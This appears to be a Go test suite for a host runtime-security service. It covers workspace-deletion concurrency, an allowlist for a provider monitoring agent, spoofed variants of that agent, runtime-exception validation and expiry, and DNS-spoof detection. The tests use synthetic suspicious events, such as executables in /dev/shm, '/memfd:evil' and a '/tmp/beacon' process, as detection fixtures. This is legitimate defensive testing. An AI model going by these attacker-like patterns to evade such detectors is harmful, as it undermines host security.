		"target_workspace_id": wsB,
	}, "", nil)
	requireStatus(t, resp, http.StatusOK)
	resp = env.request(http.MethodPost, "/api/v1/agent/logs", map[string]any{
		"events": sshFailuresAt("host-wsb", "203.0.113.11", 10, now),
	}, wsToken, nil)
	requireStatus(t, resp, http.StatusOK)
	if !env.apiServer.HasBehavioralHostForTest(wsHost) {
		t.Fatal("expected behavioral state for host in wsB")
	}
	resp = env.request(http.MethodDelete, "/api/v1/workspaces/"+wsB, nil, "", nil)
	requireStatus(t, resp, http.StatusOK)
	if env.apiServer.HasBehavioralHostForTest(wsHost) {
		t.Fatal("DeleteWorkspace did not clear behavioral state for cascaded host")
	}
	if !env.apiServer.HasBehavioralHostForTest(noopHost) {
		t.Fatal("DeleteWorkspace unexpectedly cleared unrelated workspace host state")
	}
}

func TestDeleteWorkspaceSerializesAgainstConcurrentIngest(t *testing.T) {
	t.Parallel()
	env := newRuntimeIngestEnv(t)
	env.setupAdmin()
	now := time.Now().UTC()
	env.nowMu.Lock()
	env.now = now
	env.nowMu.Unlock()

	wsC := env.createWorkspace(t, "Team C", "teamc")
	hostID, token := env.enrollHost()
	resp := env.request(http.MethodPost, "/api/v1/hosts/"+hostID+"/move", map[string]any{
		"target_workspace_id": wsC,
	}, "", nil)
	requireStatus(t, resp, http.StatusOK)

	inAppend := make(chan struct{})
	releaseAppend := make(chan struct{})
	deleteWaitingOnLock := make(chan struct{})
	var inAppendOnce, releaseOnce, lockWaitOnce sync.Once
	release := func() { releaseOnce.Do(func() { close(releaseAppend) }) }

	env.apiServer.SetHostLocksContendedHookForTest(func() {
		lockWaitOnce.Do(func() { close(deleteWaitingOnLock) })
	})
	env.faultLog.setOnAppend(func(ctx context.Context) {
		inAppendOnce.Do(func() { close(inAppend) })
		select {
		case <-releaseAppend:
		case <-ctx.Done():
		}
	})

	ingestDone := make(chan int, 1)
	deleteDone := make(chan int, 1)
	var wg sync.WaitGroup
	t.Cleanup(func() {
		env.faultLog.setOnAppend(nil)
		release()
		wg.Wait()
		env.apiServer.SetHostLocksContendedHookForTest(nil)
	})

	raw, err := json.Marshal(map[string]any{
		"events": []models.RuntimeEvent{{
			ID:        "rte_ws_del_inflight",
			Kind:      models.RuntimeKindNetConnect,
			Timestamp: now,
			Comm:      "redis-server",
			DestIP:    "198.51.100.42",
			DestPort:  443,
		}},
	})
	if err != nil {
		t.Fatalf("marshal runtime payload: %v", err)
	}

	wg.Add(1)
	go func() {
		defer wg.Done()
		client := &http.Client{Timeout: 10 * time.Second}
		req, reqErr := http.NewRequest(http.MethodPost, env.server.URL+"/api/v1/agent/runtime", bytes.NewReader(raw))
		if reqErr != nil {
			ingestDone <- 0
			return
		}
		req.Header.Set("Authorization", "Bearer "+token)
		req.Header.Set("Content-Type", "application/json")
		r, doErr := client.Do(req)
		if doErr != nil {
			ingestDone <- 0
			return
		}
		_, _ = io.Copy(io.Discard, r.Body)
		r.Body.Close()
		ingestDone <- r.StatusCode
	}()

	select {
	case <-inAppend:
	case <-time.After(5 * time.Second):
		t.Fatal("timed out waiting for runtime ingest to enter Append")
	}

	wg.Add(1)
	go func() {
		defer wg.Done()
		req, reqErr := http.NewRequest(http.MethodDelete, env.server.URL+"/api/v1/workspaces/"+wsC, nil)
		if reqErr != nil {
			deleteDone <- 0
			return
		}
		r, doErr := env.client.Do(req)
		if doErr != nil {
			deleteDone <- 0
			return
		}
		_, _ = io.Copy(io.Discard, r.Body)
		r.Body.Close()
		deleteDone <- r.StatusCode
	}()

	select {
	case status := <-deleteDone:
		t.Fatalf("DeleteWorkspace completed (%d) before blocking on in-flight ingest lock", status)
	case <-deleteWaitingOnLock:
	case <-time.After(5 * time.Second):
		t.Fatal("timed out waiting for DeleteWorkspace to block on host write lock")
	}
	select {
	case status := <-deleteDone:
		t.Fatalf("DeleteWorkspace completed (%d) while runtime ingest was still in-flight", status)
	default:
	}

	env.faultLog.setOnAppend(nil)
	release()

	if status := <-ingestDone; status != http.StatusOK {
		t.Fatalf("in-flight runtime ingest status = %d, want 200", status)
	}
	if status := <-deleteDone; status != http.StatusOK {
		t.Fatalf("DeleteWorkspace status = %d, want 200", status)
	}
	wg.Wait()

	if env.apiServer.HasBehavioralHostForTest(hostID) {
		t.Fatal("in-flight ingest repopulated behavioral state after DeleteWorkspace")
	}

	resp = env.request(http.MethodPost, "/api/v1/agent/runtime", map[string]any{
		"events": []models.RuntimeEvent{{
			ID:        "rte_ws_del_after",
			Kind:      models.RuntimeKindNetConnect,
			Timestamp: now,
			Comm:      "redis-server",
			DestIP:    "198.51.100.42",
			DestPort:  443,
		}},
	}, token, nil)
	requireStatus(t, resp, http.StatusUnauthorized)
	if env.apiServer.HasBehavioralHostForTest(hostID) {
		t.Fatal("post-delete ingest populated behavioral state for deleted workspace")
	}
}

func hostingerKVMProviderEvent() models.RuntimeEvent {
	const exe = "/dev/shm/hstgr.aB1234/f"
	return models.RuntimeEvent{
		Kind:         models.RuntimeKindExec,
		PID:          9101,
		PPID:         1,
		UID:          0,
		Comm:         "f",
		Exe:          exe,
		Args:         exe + " --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20",
		CgroupUnit:   "qemu-guest-agent.service",
		ParentComm:   "qemu-ga",
		ParentExe:    "/usr/sbin/qemu-ga",
		AncestorExes: []string{"/bin/sh", "/usr/bin/timeout", "/usr/sbin/qemu-ga"},
	}
}

func TestRuntimeKnownProviderAgentAllowedAndOptOut(t *testing.T) {
	t.Parallel()
	env := newRuntimeIngestEnv(t)
	env.setupAdmin()
	hostID, token := env.enrollHost()

	allowed := hostingerKVMProviderEvent()
	allowed.ID = "rte_provider_allowed"
	allowed.Timestamp = env.currentNow()
	resp, out := env.postRuntime(t, []models.RuntimeEvent{allowed}, token)
	requireStatus(t, resp, http.StatusOK)
	if out.Accepted != 1 || out.FindingsCreated != 0 {
		t.Fatalf("provider agent ingest = %+v, want accepted=1 findings=0", out)
	}
	if findings := env.runtimeFindings(t); len(findings) != 0 {
		t.Fatalf("provider agent produced findings: %+v", findings)
	}
	baselines, err := env.store.ListEBPFBaselines(context.Background(), models.DefaultWorkspaceID, store.EBPFBaselineFilter{HostID: hostID})
	if err != nil {
		t.Fatalf("list baselines: %v", err)
	}
	if len(baselines) != 0 {
		t.Fatalf("provider agent poisoned baselines: %+v", baselines)
	}
	logs := env.runtimeLogs(t)
	var providerLog *models.SecurityLogEvent
	for i := range logs.Events {
		if logs.Events[i].ID == allowed.ID {
			providerLog = &logs.Events[i]
		}
	}
	if providerLog == nil {
		t.Fatalf("provider agent event missing from logs: %+v", logs.Events)
	}
	if providerLog.Fields["provider_agent"] != "hostinger-kvm-monitor" || providerLog.Severity != models.SeverityInfo || providerLog.Fields["rule_id"] != "" {
		t.Fatalf("provider agent log = %+v fields=%+v", providerLog, providerLog.Fields)
	}
	if providerLog.Fields["cgroup_unit"] != "qemu-guest-agent.service" || providerLog.Fields["parent_exe"] != "/usr/sbin/qemu-ga" {
		t.Fatalf("provider agent provenance not logged: %+v", providerLog.Fields)
	}

	var policyResp struct {
		Policy models.Policy `json:"policy"`
	}
	resp = env.request(http.MethodPut, "/api/v1/policy", map[string]any{"allow_known_provider_agents": false}, "", &policyResp)
	requireStatus(t, resp, http.StatusOK)
	if policyResp.Policy.AllowKnownProviderAgents == nil || *policyResp.Policy.AllowKnownProviderAgents {
		t.Fatalf("allow_known_provider_agents = %v, want false", policyResp.Policy.AllowKnownProviderAgents)
	}

	env.advance(time.Minute)
	denied := hostingerKVMProviderEvent()
	denied.ID = "rte_provider_denied"
	denied.Timestamp = env.currentNow()
	resp, out = env.postRuntime(t, []models.RuntimeEvent{denied}, token)
	requireStatus(t, resp, http.StatusOK)
	if out.Accepted != 1 || out.FindingsCreated != 1 {
		t.Fatalf("opted-out provider agent ingest = %+v, want one finding", out)
	}
	findings := env.runtimeFindings(t)
	if len(findings) != 1 || findings[0].RuleID != ebpf.RuleMemfdExec || findings[0].Severity != models.SeverityCritical {
		t.Fatalf("opted-out provider agent findings = %+v, want CRITICAL %s", findings, ebpf.RuleMemfdExec)
	}
}

func TestRuntimeHostingerSpoofVariantsStillCritical(t *testing.T) {
	t.Parallel()
	env := newRuntimeIngestEnv(t)
	env.setupAdmin()

	variants := []struct {
		name   string
		mutate func(*models.RuntimeEvent)
	}{
		{"wrong_cgroup", func(evt *models.RuntimeEvent) { evt.CgroupUnit = "other.service" }},
		{"non_root", func(evt *models.RuntimeEvent) { evt.UID = 1000 }},
		{"missing_ancestor", func(evt *models.RuntimeEvent) { evt.AncestorExes = []string{"/bin/sh"} }},
		{"extra_arg", func(evt *models.RuntimeEvent) { evt.Args += " --extra" }},
	}
	hosts := make(map[string]string, len(variants))
	for _, variant := range variants {
		hostID, token := env.enrollNamedHost("spoof-" + variant.name)
		hosts[hostID] = variant.name
		evt := hostingerKVMProviderEvent()
		evt.ID = "rte_spoof_" + variant.name
		evt.Timestamp = env.currentNow()
		variant.mutate(&evt)
		resp, out := env.postRuntime(t, []models.RuntimeEvent{evt}, token)
		requireStatus(t, resp, http.StatusOK)
		if out.Accepted != 1 || out.FindingsCreated != 1 {
			t.Fatalf("spoof %s ingest = %+v, want one finding", variant.name, out)
		}
	}
	findings := env.runtimeFindings(t)
	if len(findings) != len(variants) {
		t.Fatalf("spoof findings = %d, want %d: %+v", len(findings), len(variants), findings)
	}
	for _, finding := range findings {
		if _, ok := hosts[finding.HostID]; !ok {
			t.Fatalf("unexpected finding host %q", finding.HostID)
		}
		if finding.RuleID != ebpf.RuleMemfdExec || finding.Severity != models.SeverityCritical {
			t.Fatalf("spoof %s finding = %s/%s, want CRITICAL %s", hosts[finding.HostID], finding.RuleID, finding.Severity, ebpf.RuleMemfdExec)
		}
	}
}

func TestRuntimeExceptionsPolicyValidationAndExpiry(t *testing.T) {
	t.Parallel()
	env := newRuntimeIngestEnv(t)
	env.setupAdmin()
	hostID, token := env.enrollHost()

	for name, body := range map[string]map[string]any{
		"weak_shm_wildcard": {"runtime_exceptions": []map[string]any{{"rule_id": ebpf.RuleMemfdExec, "exe_glob": "/dev/shm/*", "reason": "weak"}}},
		"weak_shm_path":     {"runtime_exceptions": []map[string]any{{"rule_id": ebpf.RuleMemfdExec, "exe_glob": "/dev/shm/evil", "reason": "weak"}}},
		"canary_rule":       {"runtime_exceptions": []map[string]any{{"rule_id": ebpf.RuleCanaryAccess, "exe_glob": "/usr/bin/job", "reason": "canary"}}},
		"attack_chain_rule": {"runtime_exceptions": []map[string]any{{"rule_id": ebpf.RuleAgenticAttackChain, "exe_glob": "/usr/bin/job", "reason": "chain"}}},
	} {
		resp := env.request(http.MethodPut, "/api/v1/policy", body, "", nil)
		if resp.StatusCode != http.StatusBadRequest {
			t.Fatalf("%s: status = %d, want 400", name, resp.StatusCode)
		}
	}

	expires := env.currentNow().Add(time.Hour).UTC().Format(time.RFC3339)
	var policyResp struct {
		Policy models.Policy `json:"policy"`
	}
	resp := env.request(http.MethodPut, "/api/v1/policy", map[string]any{
		"runtime_exceptions": []map[string]any{{
			"id": "rex-hostinger-maintenance", "rule_id": ebpf.RuleMemfdExec, "exe_glob": "/dev/shm/hstgr.*/f",
			"uid": 0, "parent_exe": "/usr/sbin/qemu-ga", "cgroup_unit": "qemu-guest-agent.service",
			"host_ids": []string{hostID}, "reason": "approved maintenance window", "expires_at": expires,
		}},
	}, "", &policyResp)
	requireStatus(t, resp, http.StatusOK)
	if len(policyResp.Policy.RuntimeExceptions) != 1 || policyResp.Policy.RuntimeExceptions[0].ID != "rex-hostinger-maintenance" {
		t.Fatalf("stored runtime_exceptions = %+v", policyResp.Policy.RuntimeExceptions)
	}

	matchingEvent := func(id string) models.RuntimeEvent {
		return models.RuntimeEvent{
			ID: id, Timestamp: env.currentNow(), Kind: models.RuntimeKindExec,
			PID: 9201, PPID: 1, UID: 0, Comm: "f", Exe: "/dev/shm/hstgr.aB1234/f",
			CgroupUnit: "qemu-guest-agent.service", ParentComm: "qemu-ga", ParentExe: "/usr/sbin/qemu-ga",
			AncestorExes: []string{"/usr/sbin/qemu-ga"},
		}
	}

	resp, out := env.postRuntime(t, []models.RuntimeEvent{matchingEvent("rte_exc_suppressed")}, token)
	requireStatus(t, resp, http.StatusOK)
	if out.Accepted != 1 || out.FindingsCreated != 0 {
		t.Fatalf("exception ingest = %+v, want suppressed", out)
	}
	if findings := env.runtimeFindings(t); len(findings) != 0 {
		t.Fatalf("exception suppressed event created finding: %+v", findings)
	}
	logs := env.runtimeLogs(t)
	var suppressedLog *models.SecurityLogEvent
	for i := range logs.Events {
		if logs.Events[i].ID == "rte_exc_suppressed" {
			suppressedLog = &logs.Events[i]
		}
	}
	if suppressedLog == nil || suppressedLog.Fields["runtime_exception_id"] != "rex-hostinger-maintenance" {
		t.Fatalf("suppressed log annotation = %+v", suppressedLog)
	}

	env.advance(time.Hour + time.Minute)
	resp, out = env.postRuntime(t, []models.RuntimeEvent{matchingEvent("rte_exc_expired")}, token)
	requireStatus(t, resp, http.StatusOK)
	if out.Accepted != 1 || out.FindingsCreated != 1 {
		t.Fatalf("expired exception ingest = %+v, want finding", out)
	}
	findings := env.runtimeFindings(t)
	if len(findings) != 1 || findings[0].RuleID != ebpf.RuleMemfdExec || findings[0].Severity != models.SeverityCritical {
		t.Fatalf("expired exception findings = %+v, want CRITICAL %s", findings, ebpf.RuleMemfdExec)
	}
}

func TestRuntimeHostDNSResolverFromLatestSnapshot(t *testing.T) {
	t.Parallel()
	env := newRuntimeIngestEnv(t)
	env.setupAdmin()
	_, token := env.enrollHost()

	facts := testSnapshotFacts()
	facts.Host.DNSResolvers = []string{"8.8.8.8"}
	resp := env.request(http.MethodPost, "/api/v1/ingest/snapshot", map[string]any{"collected_at": env.currentNow(), "facts": facts}, token, nil)
	requireStatus(t, resp, http.StatusOK)

	benign := models.RuntimeEvent{
		ID: "rte_dns_benign", Timestamp: env.currentNow(), Kind: models.RuntimeKindNetConnect,
		PID: 9301, UID: 1000, Comm: "worker", Exe: "/usr/bin/worker", DestIP: "8.8.8.8", DestPort: 53,
	}
	spoofed := models.RuntimeEvent{
		ID: "rte_dns_spoof", Timestamp: env.currentNow(), Kind: models.RuntimeKindNetConnect,
		PID: 9302, UID: 1000, Comm: "vulnfrog-agent", Exe: "/tmp/beacon", DestIP: "8.8.8.8", DestPort: 53,
	}
	resp, out := env.postRuntime(t, []models.RuntimeEvent{benign, spoofed}, token)
	requireStatus(t, resp, http.StatusOK)
	if out.Accepted != 2 || out.FindingsCreated != 1 {
		t.Fatalf("DNS resolver ingest = %+v, want benign suppressed and spoof flagged", out)
	}
	findings := env.runtimeFindings(t)
	if len(findings) != 1 || findings[0].RuleID != ebpf.RuleSuspiciousDNS || findings[0].Evidence["exe"] != "/tmp/beacon" {
		t.Fatalf("DNS findings = %+v, want spoofed /tmp/beacon %s", findings, ebpf.RuleSuspiciousDNS)
	}
}

func TestRuntimeMemfdExecFingerprintNormalization(t *testing.T) {
	t.Parallel()
	env := newRuntimeIngestEnv(t)
	env.setupAdmin()
	_, token := env.enrollHost()

	post := func(id, exe, comm string) models.Finding {
		t.Helper()
		resp, out := env.postRuntime(t, []models.RuntimeEvent{{
			ID: id, Timestamp: env.currentNow(), Kind: models.RuntimeKindExec,
			UID: 1000, Comm: comm, Exe: exe,
		}}, token)
		requireStatus(t, resp, http.StatusOK)
		if out.Accepted != 1 || out.FindingsCreated != 1 {
			t.Fatalf("%s ingest = %+v, want one finding", exe, out)
		}
		snap := env.faultStore.findingsSnapshot()
		if len(snap) != 1 {
			t.Fatalf("%s findings snapshot = %d, want 1", exe, len(snap))
		}
		return snap[0]
	}

	first := post("rte_fp_hostinger_1", "/dev/shm/hstgr.abc123/f", "f")
	second := post("rte_fp_hostinger_2", "/dev/shm/hstgr.xyz789/f", "f")
	if first.RuleID != ebpf.RuleMemfdExec || second.RuleID != ebpf.RuleMemfdExec {
		t.Fatalf("fingerprint rules = %s/%s, want %s", first.RuleID, second.RuleID, ebpf.RuleMemfdExec)
	}
	if first.Fingerprint != second.Fingerprint {
		t.Fatalf("hostinger path fingerprints differ: %q vs %q", first.Fingerprint, second.Fingerprint)
	}
	evil := post("rte_fp_memfd_evil", "/memfd:evil", "f")
	if evil.Fingerprint == first.Fingerprint {
		t.Fatalf("memfd evil shared hostinger fingerprint %q", evil.Fingerprint)
	}
	findings := env.runtimeFindings(t)
	if len(findings) != 2 {
		t.Fatalf("persisted findings = %d, want 2: %+v", len(findings), findings)
	}
}

func TestUpdatePolicyMaxSuppressionHoursValidatesExistingRuntimeExceptions(t *testing.T) {
	t.Parallel()
	env := newTestEnv(t)
	env.setupAdmin()
	uid := uint32(0)
	resp := env.request(http.MethodPut, "/api/v1/policy", map[string]any{
		"runtime_exceptions": []models.RuntimeException{{
			RuleID: ebpf.RuleMemfdExec, ExeGlob: "/dev/shm/hstgr.*/f", UID: &uid,
			CgroupUnit: "qemu-guest-agent.service", HostIDs: []string{"h1"}, Reason: "provider monitor",
		}},
	}, "", nil)
	requireStatus(t, resp, http.StatusOK)

	resp = env.request(http.MethodPut, "/api/v1/policy", map[string]any{
		"max_suppression_hours": 24,
	}, "", nil)
	requireStatus(t, resp, http.StatusBadRequest)
}
